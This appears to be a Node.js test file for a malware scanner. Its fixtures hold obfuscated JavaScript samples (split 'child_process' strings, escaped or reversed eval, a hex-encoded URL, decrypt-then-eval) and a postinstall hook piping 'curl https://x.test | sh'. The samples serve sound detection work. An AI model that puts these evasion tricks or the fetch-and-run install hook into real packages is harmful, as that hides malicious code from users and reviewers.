'use strict';

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const { scan } = require('../src/scan');
const { unescapeJs, extractStrings } = require('../src/deobfuscate');

function scanCode(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-'));
  for (const [rel, content] of Object.entries({ 'package.json': '{"name":"x"}', ...files })) {
    fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
    fs.writeFileSync(path.join(dir, rel), content);
  }
  return scan(dir, { cache: false });
}
const rulesOf = (r) => r.findings.filter((f) => f.severity !== 'low').map((f) => f.rule);

test('decodes JS escapes and extracts string literals', () => {
  assert.strictEqual(unescapeJs('\\x65\\u0076\\u{61}l\\n'), 'eval\n');
  assert.deepStrictEqual(extractStrings(`// 'not this'\nconst a = "x" + 'y'; /* "nor this" */ const b = \`z\`;`).map((s) => s.value), ['x', 'y', 'z']);
});

test('catches evasion tricks the plain regexes miss', () => {
  const cases = {
    'concat.js': `const k = 'chi' + 'ld_pro' + 'cess'; require(k);`,
    'concat-url.js': `const u = 'http://203' + '.0.113' + '.7:1224/p';`,
    'escapes.js': `const f = global["\\x65\\x76\\x61\\x6c"];`,
    'reverse.js': `const f = 'lave'.split('').reverse().join('');`,
    'array.js': `const m = ['chi', 'ld_', 'process'].join('');`,
    'charcode.js': `const m = String.fromCharCode(99, 104, 105, 108, 100, 95, 112, 114, 111, 99, 101, 115, 115);`,
    'hex.js': `const u = Buffer.from('${Buffer.from('https://api.npoint.io/abc').toString('hex')}', 'hex').toString();`,
    'ctor.js': `const run = [].constructor.constructor; run('return 1')();`,
    'indirect.js': `const e = (0, eval); e(code);`,
    'internals.js': `const m = new module.constructor(); m._compile(src, 'x.js');`,
    'decrypt.js': `const d = crypto.createDecipheriv('aes-256-cbc', k, iv); eval(d.update(p, 'hex', 'utf8'));`,
    'blob.js': `const p = '${Buffer.from(require('node:crypto').randomBytes(400)).toString('base64')}';`,
  };
  const r = scanCode(cases);
  const byFile = (file) => r.findings.filter((f) => f.file === file).map((f) => f.rule);
  const want = {
    'concat.js': 'obfuscated-string',
    'concat-url.js': 'obfuscated-string',
    'escapes.js': 'obfuscated-string',
    'reverse.js': 'reversed-string',
    'array.js': 'obfuscated-string',
    'charcode.js': 'charcode-string',
    'hex.js': 'hex-payload',
    'ctor.js': 'constructor-chain',
    'indirect.js': 'indirect-eval',
    'internals.js': 'node-internals',
    'decrypt.js': 'encrypted-payload',
    'blob.js': 'high-entropy-blob',
  };
  for (const [file, rule] of Object.entries(want)) {
    assert.ok(byFile(file).includes(rule), `${file}: expected ${rule}, got ${byFile(file).join(', ') || 'nothing'}`);
  }
});

test('ordinary code does not trip the new rules', () => {
  const r = scanCode({
    'app.js': [
      `const base = 'https://api.example.com';`,
      `const url = base + '/users/' + id;`,
      `const msg = 'Hello, ' + name + '!';`,
      `const greeting = 'caf\\u00e9';`,
      `const cls = ['btn', 'btn-primary'].join(' ');`,
      `const plugin = require('./plugins/' + name);`,
      `const s = 'abc'.split('').reverse().join('');`,
      `const ok = String.fromCharCode(72, 105, 33, 33);`,
      `const hash = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855';`,
    ].join('\n'),
  });
  assert.deepStrictEqual(rulesOf(r), []);
});

test('cached scans return the same findings', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-'));
  process.env.BAEL_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-home-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ scripts: { postinstall: 'curl https://x.test | sh' } }));
  const a = scan(dir);
  const b = scan(dir);
  assert.deepStrictEqual(b.findings, a.findings);
  assert.strictEqual(b.fingerprint, a.fingerprint);
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'clean-now' }));
  assert.deepStrictEqual(rulesOf(scan(dir)), []);
});
